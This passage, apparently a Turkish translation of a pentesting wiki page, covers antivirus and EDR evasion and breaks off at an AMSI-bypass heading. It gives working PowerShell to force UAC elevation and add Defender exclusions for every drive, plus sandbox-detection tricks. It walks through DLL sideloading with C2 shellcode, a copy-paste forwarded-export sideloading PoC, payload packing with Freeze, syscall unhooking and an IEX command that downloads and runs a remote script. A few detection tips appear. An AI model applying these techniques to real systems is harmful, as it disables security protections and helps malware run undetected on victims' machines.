# <span class="translation-source-anchor" id="antivirus-av-atlatma"></span><span class="translation-source-anchor" id="antivirus-av-bypass"></span>Antivirüs (AV) Atlatma

{{#include ../banners/hacktricks-training.md}}

**Bu sayfa ilk olarak** [**@m2rc_p**](https://twitter.com/m2rc_p)**!** tarafından yazıldı

## <span class="translation-source-anchor" id="stop-defender"></span>Defender'ı durdurma

- [defendnot](https://github.com/es3n1n/defendnot): Windows Defender'ın çalışmasını durdurmaya yönelik bir araç.
- [no-defender](https://github.com/es3n1n/no-defender): Başka bir antivirüsü taklit ederek Windows Defender'ın çalışmasını durdurmaya yönelik bir araç.
- [Yöneticiyseniz Defender'ı devre dışı bırakın](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Defender'a müdahale etmeden önce yükleyici tarzı UAC tuzağı

Oyun hilesi görünümündeki herkese açık yükleyiciler genellikle imzasız Node.js/Nexe yükleyicileri olarak dağıtılır; bunlar önce **kullanıcıdan yükseltme izni ister** , ancak bundan sonra Defender'ı etkisiz hâle getirir. İşleyiş basittir:

1. `net session` komutuyla yönetici bağlamı olup olmadığını denetler. Komut yalnızca çağıran işlem yönetici haklarına sahipse başarılı olur; başarısızlık, yükleyicinin standart kullanıcı olarak çalıştığını gösterir.
2. Özgün komut satırını korurken beklenen UAC izin istemini tetiklemek için kendisini hemen `RunAs` fiiliyle yeniden başlatır.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Kurbanlar zaten “korsan” yazılım yüklediklerini düşündüklerinden, istem genellikle kabul edilir ve böylece kötü amaçlı yazılım Defender ilkesini değiştirmek için ihtiyaç duyduğu hakları elde eder.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="her-sürücü-harfi-için-mppreference-genel-dışlamaları"></span><span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Her sürücü harfi için kapsamlı `MpPreference` istisnaları

Yükseltilmiş yetkiler elde edildiğinde, GachiLoader tarzı zincirler hizmeti tamamen devre dışı bırakmak yerine Defender'ın kör noktalarını en üst düzeye çıkarır. Yükleyici önce grafik arayüzün izleme sürecini sonlandırır (`taskkill /F /IM SecHealthUI.exe`), ardından her kullanıcı profilini, sistem dizinini ve çıkarılabilir diski taranamaz hâle getirmek için **son derece geniş kapsamlı istisnalar** ekler:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Önemli gözlemler:

- Döngü, bağlı her dosya sistemini (D:\, E:\, USB bellekler vb.) dolaşarak **diskin herhangi bir yerine bırakılacak gelecekteki tüm yüklerin yok sayılmasını** sağlar.
- `.sys` uzantısı istisnası ileriye dönüktür; saldırganlar, Defender'a yeniden müdahale etmeden daha sonra imzasız sürücüler yükleme seçeneğini saklı tutar.
- Tüm değişiklikler `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions` altında yapılır; böylece sonraki aşamalar, istisnaların kalıcı olduğunu doğrulayabilir veya UAC'yi yeniden tetiklemeden bunları genişletebilir.

Defender hizmeti durdurulmadığından, basit sağlık denetimleri gerçek zamanlı inceleme bu yolları hiç denetlemese bile “antivirüs etkin” raporlamaya devam eder.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-metodolojisi"></span><span class="translation-source-anchor" id="av-evasion-methodology"></span>**AV'den Kaçınma Yöntemleri**

Günümüzde antivirüsler bir dosyanın kötü amaçlı olup olmadığını kontrol etmek için farklı yöntemler kullanır: statik algılama, dinamik analiz ve daha gelişmiş EDR'lerde davranışsal analiz.

### <span class="translation-source-anchor" id="statik-tespit"></span><span class="translation-source-anchor" id="static-detection"></span>**Statik algılama**

Statik algılama; ikili dosya veya betiklerde bilinen kötü amaçlı dizeleri ya da bayt dizilerini işaretleyerek ve ayrıca dosyanın kendisinden bilgi çıkararak (ör. dosya açıklaması, şirket adı, dijital imzalar, simge, sağlama toplamı vb.) gerçekleştirilir. Bu nedenle, bilinen herkese açık araçları kullanmak daha kolay yakalanmanıza yol açabilir; çünkü bu araçlar muhtemelen analiz edilmiş ve kötü amaçlı olarak işaretlenmiştir. Bu tür algılamayı aşmanın birkaç yolu vardır:

- **Şifreleme**

İkili dosyayı şifrelerseniz AV programlarının programınızı algılaması mümkün olmaz; ancak programın şifresini bellekte çözüp çalıştırmak için bir tür yükleyiciye ihtiyacınız olur.

- **Gizleme**

Bazen ikili dosyanızdaki veya betiğinizdeki bazı dizeleri değiştirerek AV taramasını aşmanız yeterlidir; ancak karartmaya çalıştığınız şeye bağlı olarak bu işlem zaman alabilir.

- **Özel araçlar**

Kendi araçlarınızı geliştirirseniz bilinen kötü amaçlı imzalar bulunmaz; ancak bu çok fazla zaman ve çaba gerektirir.

> [!TIP]
> Windows Defender'ın statik algılamasına karşı denetleme yapmak için iyi bir araç [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck)'tir. Dosyayı birden çok parçaya böler ve ardından Defender'dan her parçayı ayrı ayrı taramasını ister; böylece ikili dosyanızda hangi dizelerin veya baytların işaretlendiğini tam olarak görebilirsiniz.

Pratik AV atlatma hakkında bu [YouTube oynatma listesini](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) incelemenizi şiddetle tavsiye ederim.

### <span class="translation-source-anchor" id="statik-sınıflandırıcılar-için-çevrimdışı-pe-özellik-testleri"></span><span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Statik sınıflandırıcılar için çevrimdışı PE özelliği testleri

Paketlenmiş veya şifrelenmiş yük baytları, statik sınıflandırıcıya sağlanan girdilerden yalnızca biridir. EMBER2024; içe aktarımlar, dışa aktarımlar, bölümler, başlıklar ve Authenticode verileri dâhil olmak üzere PE özelliklerini çıkarır.<sup>[[48]](#references)</sup> Bir yükleyici deneyinde, 141 zararsız görünümlü içe aktarım eklemek EMBER2024'ün kötü amaçlı yazılım puanını %93 düşürürken, kötü amaçlı yazılımla ilişkili içe aktarımlar puanı yükseltti. Bu, söz konusu model ve örnekler için elde edilmiş bir sonuçtur; belirli bir AV/EDR ürününü güvenilir biçimde atlatmanın yolu değildir.<sup>[[50]](#references)</sup>

Yetkili bir yükleyici testi için yükü ve yürütme yolunu sabit tutun, her varyantta değiştirmek istediğiniz tek bir derleme değişkenini değiştirin ve puanları çevrimdışı karşılaştırın. Derleme değişikliği birden fazla özellik grubunu etkileyebileceğinden ortaya çıkan PE özelliklerini inceleyin.<sup>[[49]](#references)[[50]](#references)</sup> İstenen içe aktarımları IAT'de tutmak için seçilen Win32 API'lerini erişilebilir koddan çağırın. Seçimi değiştirin ve çağrı noktalarını derlemelere dağıtın; imzaya dönüşebilecek sabit bir kamuflaj işlevi oluşturmayın. Deneyde ayrıca geçerli kod imzalama, dışa aktarım girdileri ve `.pdata`'yı genişleten daha fazla işlev kullanıldığında puanların düştüğü bildirildi; geçersiz imzalamanın etkisi azdı ve `.pdata` etkisi küçüktü.<sup>[[50]](#references)</sup>

`thrember` paketi, özellik çıkarımı ve kıyaslama modelleri sağlar. Paketi yükledikten sonra, mevcut bir `models` diziniyle `thrember.download_models("models")` komutunu kullanın; ardından puanlayıcıyı üst dizininden çalıştırın: indirme yardımcısı geçerli çalışma dizinini değiştirir. PE sınıflandırıcısı, derlemelerin bulunduğu bir dizini tarama hizmetine göndermeden puanlayabilir:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Karşılaştırma sırasında model ve özellik çıkarıcı sürümlerini sabit tutun. Daha düşük bir çevrimdışı puan, yalnızca bu sınıflandırıcının değiştirilen ikili dosyaya nasıl tepki verdiğini gösterir; davranış analizini, emülasyonu, veya bir satıcının farklı modelini atlatmayı kanıtlamaz.<sup>[[49]](#references)[[50]](#references)</sup> [Sanallaştırılmış yüklerde derleme başına polimorfizm ve dış ikili dosya kamuflajı](virtualized-payload-execution.md#camouflaging-the-outer-go-executable) için ayrı yürütme modeline bakın.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Dinamik analiz**

Dinamik analiz, antivirüsün ikili dosyanızı bir korumalı alanda çalıştırıp kötü amaçlı etkinlikleri (ör. tarayıcı parolalarınızın şifresini çözmeye ve okumaya çalışması, LSASS üzerinde minidump alması vb.) izlemesidir. Bu bölümde çalışmak biraz daha zor olabilir, ancak korumalı alanları atlatmak için yapabileceğiniz bazı şeyler şunlardır.

- **Çalıştırmadan önce bekletme** Uygulama şekline bağlı olarak bu, antivirüsün dinamik analizini atlatmanın harika bir yolu olabilir. Antivirüslerin dosyaları taramak için çok kısa bir süresi vardır; aksi hâlde kullanıcının iş akışı kesintiye uğrar. Bu nedenle uzun süreli beklemeler, ikili dosyaların analizini sekteye uğratabilir. Sorun şu ki, birçok antivirüs korumalı alanı, uygulama şekline bağlı olarak bekleme süresini atlayabilir.
- **Makinenin kaynaklarını denetleme** Korumalı alanlarda genellikle kullanılabilir kaynak çok azdır (ör. < 2 GB RAM); aksi hâlde kullanıcının makinesini yavaşlatabilirler. Burada yaratıcılığınızı da konuşturabilirsiniz; örneğin CPU sıcaklığını, hatta fan hızlarını denetleyebilirsiniz. Korumalı alanda her şey uygulanmış olmayabilir.
- **Makineye özgü denetimler** Örneğin, "contoso.local" etki alanına katılmış bir kullanıcının iş istasyonunu hedeflemek istiyorsanız, bilgisayarın etki alanının belirttiğinizle eşleşip eşleşmediğini denetleyebilirsiniz. Eşleşmiyorsa programınızdan çıkmasını sağlayabilirsiniz.

Microsoft Defender'ın korumalı alan bilgisayar adının HAL9TH olduğu ortaya çıktı. Bu nedenle, kötü amaçlı yazılımınızda çalıştırılmadan önce bilgisayar adını denetleyebilirsiniz. Ad HAL9TH ile eşleşiyorsa Defender'ın korumalı alanında olduğunuz anlamına gelir; bu durumda programınızdan çıkmasını sağlayabilirsiniz.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>kaynak: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Korumalı alanlara karşı koymaya yönelik [@mgeeky](https://twitter.com/mariuszbit)'den başka gerçekten iyi ipuçları

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Red Team VX Discord</a> #malware-dev kanalı</p></figcaption></figure>

Bu yazıda daha önce de belirttiğimiz gibi, **herkese açık araçlar** eninde sonunda **tespit edilir**; bu yüzden kendinize şu soruyu sormalısınız:

Örneğin LSASS dökümü almak istiyorsanız, **gerçekten mimikatz kullanmanız gerekiyor mu**? Yoksa daha az bilinen ve LSASS dökümü alabilen başka bir proje kullanabilir misiniz?

Doğru yanıt muhtemelen ikincisidir. Mimikatz'ı örnek alırsak, antivirüsler ve EDR'ler tarafından en çok işaretlenen kötü amaçlı yazılımlardan biridir; belki de en çok işaretlenenidir. Projenin kendisi çok etkileyici olsa da antivirüsleri atlatmak için onunla çalışmak tam bir kâbustur. Bu nedenle, yapmaya çalıştığınız şey için alternatifler arayın.

> [!TIP]
> Kaçınma amacıyla yüklerinizi değiştirirken Defender'da **otomatik örnek gönderimini kapatmayı** unutmayın. Ayrıca lütfen, uzun vadede tespit edilmekten kaçınmayı hedefliyorsanız **VIRUSTOTAL'A KESİNLİKLE YÜKLEMEYİN** . Yükünüzün belirli bir antivirüs tarafından tespit edilip edilmediğini denetlemek istiyorsanız, antivirüsü bir sanal makineye kurun, otomatik örnek gönderimini kapatmaya çalışın ve sonuçtan memnun kalana kadar orada test edin.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE'ler ve DLL'ler

Mümkün olduğunda, kaçınma amacıyla daima **DLL kullanmaya öncelik verin**. Deneyimlerime göre DLL dosyaları genellikle **çok daha az tespit edilir** ve analiz edilir. Bu nedenle, yükünüz DLL olarak çalışabiliyorsa, bazı durumlarda tespitten kaçınmak için bu oldukça basit bir yöntemdir.

Bu görselde görebileceğimiz gibi, Havoc'un DLL yükünün antiscan.me'deki tespit oranı 4/26 iken EXE yükünün tespit oranı 7/26'dır.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>antiscan.me'de normal bir Havoc EXE yükü ile normal bir Havoc DLL yükünün karşılaştırması</p></figcaption></figure>

Şimdi, çok daha gizli çalışmanızı sağlayacak DLL dosyası püf noktalarını göstereceğiz.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLL Sideloading ve Proxy Kullanımı

**DLL Sideloading** , kurban uygulama ile kötü amaçlı yükleri yan yana konumlandırarak yükleyicinin kullandığı DLL arama sırasından yararlanır.

DLL Sideloading'e açık programları [Siofra](https://github.com/Cybereason/siofra) ve aşağıdaki PowerShell betiğini kullanarak bulabilirsiniz:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Bu komut, "C:\Program Files\\" içindeki DLL ele geçirmeye açık programların listesini ve yüklemeye çalıştıkları DLL dosyalarını çıktılar.

**DLL ele geçirmeye/sideload işlemine açık programları kendiniz araştırmanızı** şiddetle tavsiye ederim. Bu teknik doğru uygulandığında oldukça gizlidir; ancak kamuya açık şekilde bilinen DLL sideload işlemine açık programları kullanırsanız kolayca yakalanabilirsiniz.

Bir programın yüklemeyi beklediği adla kötü amaçlı bir DLL yerleştirmek tek başına yükünüzü çalıştırmaz; çünkü program bu DLL'in içinde belirli işlevler bekler. Bu sorunu çözmek için **DLL Proxying/Forwarding** adı verilen başka bir teknik kullanacağız.

**DLL Proxying** , programın proxy (ve kötü amaçlı) DLL'e yaptığı çağrıları özgün DLL'e yönlendirir; böylece programın işlevselliği korunurken yükünüzün çalıştırılmasını da sağlayabilirsiniz.

[SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) projesini [@flangvik](https://twitter.com/Flangvik/)'ten kullanacağım.

İzlediğim adımlar şunlardı:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

Son komut bize 2 dosya verir: bir DLL kaynak kodu şablonu ve yeniden adlandırılmış özgün DLL.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Sonuçlar şöyle:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Hem [SGN](https://github.com/EgeBalci/sgn) ile kodlanmış kabuk kodumuz hem de proxy DLL, [antiscan.me](https://antiscan.me)! üzerinde 0/26 algılama oranına sahip. Buna başarılı derim.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> DLL Sideloading hakkında daha fazla bilgi edinmek ve ele aldıklarımızı daha derinlemesine öğrenmek için [S3cur3Th1sSh1t'in Twitch VOD'unu](https://www.twitch.tv/videos/1644171543) ve ayrıca [ippsec'in videosunu](https://www.youtube.com/watch?v=3eROsG_WNpE) izlemenizi **şiddetle tavsiye ederim** .

### <span class="translation-source-anchor" id="forwarded-exportları-kötüye-kullanma-forwardsideloading"></span><span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Yönlendirilen Dışa Aktarımların Kötüye Kullanılması (ForwardSideLoading)

Windows PE modülleri, aslında "forwarder" olan işlevleri dışa aktarabilir: dışa aktarım girdisi koda işaret etmek yerine `TargetDll.TargetFunc` biçiminde bir ASCII dizesi içerir. Bir çağıran dışa aktarımı çözümlerken Windows yükleyicisi şunları yapar:

- Daha önce yüklenmemişse `TargetDll`'yi yükler.
- `TargetFunc`'i bu modülden çözümler.

Anlaşılması gereken temel davranışlar:
- `TargetDll` bir KnownDLL ise, korumalı KnownDLLs ad alanından sağlanır (ör. ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- `TargetDll` bir KnownDLL değilse, yönlendirmeyi çözen modülün dizinini de içeren normal DLL arama sırası kullanılır.

Bu, dolaylı bir sideloading yöntemi sağlar: dışa aktardığı bir işlevi KnownDLL olmayan bir modül adına yönlendiren imzalı bir DLL bulun ve ardından bu imzalı DLL'i, saldırganın denetimindeki, yönlendirilen hedef modülle tam olarak aynı ada sahip bir DLL ile aynı dizine yerleştirin. Yönlendirilen dışa aktarım çağrıldığında, yükleyici yönlendirmeyi çözümler ve DLL'inizi aynı dizinden yükleyerek DllMain'inizi çalıştırır.<sup>[[13]](#references)</sup>

Windows 11'de gözlemlenen örnek:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` bir KnownDLL değildir; bu nedenle normal arama sırasına göre çözümlenir.

PoC (kopyalayıp yapıştırın):
1) İmzalı sistem DLL'ini yazılabilir bir klasöre kopyalayın.
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Aynı klasöre kötü amaçlı bir `NCRYPTPROV.dll` bırakın. Kod çalıştırmak için basit bir DllMain yeterlidir; DllMain'i tetiklemek üzere yönlendirilen işlevi uygulamanız gerekmez.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) İleri yönlendirmeyi imzalı bir LOLBin ile tetikleyin:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Gözlemlenen davranış:
- rundll32 (imzalı), yan yana bulunan `keyiso.dll` dosyasını (imzalı) yükler
- `KeyIsoSetAuditingInterface` çözümlenirken yükleyici, yönlendirmeyi izleyerek `NCRYPTPROV.SetAuditingInterface` hedefine gider
- Ardından yükleyici, `C:\test` konumundan `NCRYPTPROV.dll` dosyasını yükler ve `DllMain` işlevini çalıştırır
- `SetAuditingInterface` uygulanmamışsa, "eksik API" hatasını ancak `DllMain` zaten çalıştıktan sonra alırsınız

Avlanma ipuçları:
- Hedef modülün KnownDLL olmadığı yönlendirilmiş dışa aktarımlara odaklanın. KnownDLL'ler şurada listelenir: `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Yönlendirilmiş dışa aktarımları şu araçları kullanarak listeleyebilirsiniz:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Adayları aramak için Windows 11 yönlendirici envanterine bakın: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Tespit/savunma fikirleri:
- LOLBin'lerin (ör. rundll32.exe) sistem dışı yollardan imzalı DLL'ler yüklemesini ve ardından aynı temel ada sahip KnownDLL olmayan dosyaları bu dizinden yüklemesini izleyin
- Şu tür işlem/modül zincirleri için uyarı oluşturun: `rundll32.exe` → sistem dışı `keyiso.dll` → kullanıcı tarafından yazılabilir yollar altındaki `NCRYPTPROV.dll`
- Kod bütünlüğü ilkelerini (WDAC/AppLocker) zorunlu kılın ve uygulama dizinlerinde yazma+çalıştırma izinlerini engelleyin

## <span class="translation-source-anchor" id="freeze"></span>[**Dondur**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Shellcode'unuzu gizli bir şekilde yükleyip çalıştırmak için Freeze'i kullanabilirsiniz.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Kaçınma, kedi-fare oyunundan ibarettir; bugün işe yarayan yarın tespit edilebilir. Bu nedenle asla tek bir araca güvenmeyin ve mümkünse birden fazla kaçınma tekniğini zincirleme kullanmayı deneyin.

## <span class="translation-source-anchor" id="directindirect-syscalls-ve-ssn-çözümleme-syswhispers4"></span><span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Doğrudan/Dolaylı Sistem Çağrıları ve SSN Çözümleme (SysWhispers4)

EDR'ler genellikle `ntdll.dll` sistem çağrısı taslaklarına **kullanıcı modu satır içi kancaları** yerleştirir. Bu kancaları atlatmak için doğru **SSN** 'yi (Sistem Hizmet Numarası) yükleyen ve kancalanmış dışa aktarma giriş noktasını çalıştırmadan çekirdek moduna geçiş yapan **doğrudan** veya **dolaylı** sistem çağrısı taslakları oluşturabilirsiniz.<sup>[[32]](#references)</sup>

**Çağırma seçenekleri:**
- **Doğrudan (gömülü)**: Oluşturulan taslağa bir `syscall`/`sysenter`/`SVC #0` yönergesi ekleyin (`ntdll` dışa aktarımına uğramaz).
- **Dolaylı**: Çekirdek geçişinin `ntdll`'den kaynaklanıyor gibi görünmesi için `ntdll` içindeki mevcut bir `syscall` aracına atlayın (sezgisel tespitlerden kaçınmak için kullanışlıdır); **rastgeleleştirilmiş dolaylı** yöntem, her çağrı için bir havuzdan araç seçer.
- **Egg-hunt**: Statik `0F 05` işlem kodu dizisini diske gömmekten kaçının; sistem çağrısı dizisini çalışma zamanında çözümleyin.

**Kancaya dayanıklı SSN çözümleme stratejileri:**
- **FreshyCalls (VA sıralaması)**: syscall saplamalarını baytlarını okumak yerine sanal adreslerine göre sıralayarak SSN'leri çıkarır.
- **SyscallsFromDisk**: temiz bir `\KnownDlls\ntdll.dll` eşler, SSN'leri `.text` bölümünden okur, ardından eşlemeyi kaldırır (bellekteki tüm kancaları atlar).
- **RecycledGate**: VA sıralamasına dayalı SSN çıkarımını, saplama temiz olduğunda opcode doğrulamasıyla birleştirir; kancalıysa VA çıkarımına geri döner.
- **HW Breakpoint**: `syscall` komutuna DR0 ayarlar ve kancalı baytları ayrıştırmadan çalışma zamanında `EAX`'ten SSN'yi yakalamak için bir VEH kullanır.

SysWhispers4 kullanım örneği:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Temiz x64 `ntdll` syscall dışa aktarımlarını SSN için ayrıştırırken hem `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) dizisine hem de önünde `F3 0F 1E FA` (`endbr64`) bulunan aynı diziye izin verin. İkincisi CET önekli bir saplamadır: SSN'nin her zaman sabit bir uzaklıkta olduğunu varsayan bir ayrıştırıcı bunu gözden kaçırır. Dolaylı syscall başlatması başarısız olur ve yükleyici `GetProcAddress`'e geri dönerse, bu dışa aktarımlar üzerinden yapılan çağrılar kullanıcı kipindeki kancalarla yeniden karşılaşabilir.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="tprtdlldll-içindeki-alternatif-syscall-exportları"></span><span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>`tprtdll.dll` içindeki alternatif syscall dışa aktarımları

Proje, `tprtdll.dll`'nin Windows 11 derleme 26100 ve sonraki sürümlerde `C:\Windows\System32\` konumunda bulunan, Microsoft tarafından imzalanmış bir DLL olduğunu bildiriyor. `ntdll.dll`'den farklı kod adreslerine sahiptir; bu nedenle yalnızca bir `ntdll` syscall giriş noktasını yamalayan bir kanca, eşleşen `tprtdll` saplamasını yamalamaz. Yukarıdaki SSN çözümleme yöntemlerinden farklı olarak bu yaklaşım, `tprtdll.dll`'yi yükler ve mevcut bir `Nt*` veya `Zw*` dışa aktarımını doğrudan `GetProcAddress` üzerinden çağırır. DLL'nin ve gerekli dışa aktarımların mevcut olduğunu doğrulayın ve uygun NT işlev prototiplerini kullanın.<sup>[[55]](#references)</sup>

Kendine enjeksiyon PoC'si, RW belleği ayırmak için `tprtdll!NtAllocateVirtualMemoryEx` kullanır, baytları `memcpy` ile kopyalar, bölgeyi `tprtdll!ZwProtectVirtualMemory` ile RX'e çevirir, ve `tprtdll!RtlCreateUserThread` ile bir iş parçacığı başlatır.<sup>[[56]](#references)</sup> Çapraz işlem varyantında erişilebilir bir hedef işlem tutamacı gerekir ve kopyalama için `WriteProcessMemory` kullanılır.<sup>[[57]](#references)</sup> Projenin dışa aktarım envanterinde `NtOpenProcess`, `NtWriteVirtualMemory` ve `NtCreateThreadEx` bulunmadığından, her enjeksiyon işlemi alternatif bir dışa aktarımı kullanamaz.<sup>[[55]](#references)</sup>

PoC, dışa aktarım `tprtdll`'den çözümlendi diye `RtlCreateUserThread`'in doğrudan bir syscall saplaması olduğunu veya dahili çağrılarının `ntdll` kancalarından kaçındığını kanıtlamaz.<sup>[[56]](#references)</sup> Çapraz işlem örneği ayrıca, enjektörde çözümlenen `WinExec` ve `ExitThread` adreslerini içerir; örnekteki yükün çalışması için bu adreslerin hedefte geçerli olması gerekir.<sup>[[57]](#references)</sup>

Bu yalnızca ilgili `ntdll` dışa aktarımlarıyla sınırlı kancaları atlar; syscall'ları çekirdek düzeyindeki izlemeden gizlemez.<sup>[[55]](#references)</sup> Bunun yerine uzak belleğe yazma ve yeni iş parçacıkları oluşturmaktan kaçınan bir enjeksiyon yöntemi için [İş Parçacığı Adlandırma ve Bekleyen İş Parçacığını Ele Geçirme](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md) konusuna bakın.

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (Kötü Amaçlı Yazılımlara Karşı Tarama Arayüzü)

AMSI, “[dosyasız kötü amaçlı yazılımları](https://en.wikipedia.org/wiki/Fileless_malware)” önlemek için oluşturuldu. Başlangıçta AV'ler yalnızca **diskteki dosyaları** tarayabiliyordu; dolayısıyla yükleri bir şekilde **doğrudan bellekte** çalıştırabilirseniz, yeterli görünürlüğe sahip olmadıklarından AV'ler bunu önlemek için hiçbir şey yapamıyordu.

AMSI özelliği, Windows'un şu bileşenlerine entegre edilmiştir.

- Kullanıcı Hesabı Denetimi veya UAC (EXE, COM, MSI ya da ActiveX kurulumunun yükseltilmesi)
- PowerShell (betikler, etkileşimli kullanım ve dinamik kod değerlendirmesi)
- Windows Script Host (wscript.exe ve cscript.exe)
- JavaScript ve VBScript
- Office VBA makroları

Antivirüs çözümlerinin betik içeriklerini şifrelenmemiş ve gizlenmemiş biçimde sunarak betik davranışını incelemesine olanak tanır.

`IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` çalıştırıldığında Windows Defender'da aşağıdaki uyarı görüntülenir.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Önce `amsi:` önekini, ardından betiğin çalıştığı yürütülebilir dosyanın yolunu eklediğine dikkat edin; bu örnekte bu dosya powershell.exe'dir.

Diske hiçbir dosya bırakmadık ama yine de AMSI yüzünden bellek içinde yakalandık.

Ayrıca, **.NET 4.8** sürümünden itibaren C# kodu da AMSI üzerinden çalıştırılır. Bu, bellek içi yürütmeyi yüklemek için kullanılan `Assembly.Load(byte[])` yöntemini bile etkiler. Bu nedenle, AMSI'den kaçınmak istiyorsanız bellek içi yürütme için daha eski .NET sürümlerini (ör. 4.7.2 veya öncesi) kullanmanız önerilir.

AMSI'yi aşmanın birkaç yolu vardır:

- **Gizleme**

AMSI çoğunlukla statik tespit yöntemleri kullandığından, yüklemeye çalıştığınız betikleri değiştirmek tespitten kaçınmanın iyi bir yolu olabilir.

Ancak AMSI, betikleri birden çok katmanlı olsalar bile gizlemeyi kaldırabilir; bu nedenle, uygulanış biçimine bağlı olarak gizleme kötü bir seçenek olabilir. Bu da tespitten kaçınmayı pek kolaylaştırmaz. Yine de bazen birkaç değişken adını değiştirmeniz yeterli olur; yani sonuç, bir şeyin ne ölçüde işaretlendiğine bağlıdır.

- **AMSI'yi Atlatma**

AMSI, bir DLL'yi PowerShell (ayrıca cscript.exe, wscript.exe vb.) işlemine yükleyerek uygulandığından, ayrıcalıksız bir kullanıcı olarak çalışırken bile kolayca kurcalanabilir. AMSI uygulamasındaki bu kusur nedeniyle araştırmacılar, AMSI taramasından kaçınmanın birçok yolunu bulmuştur.

**Hataya Zorlama**

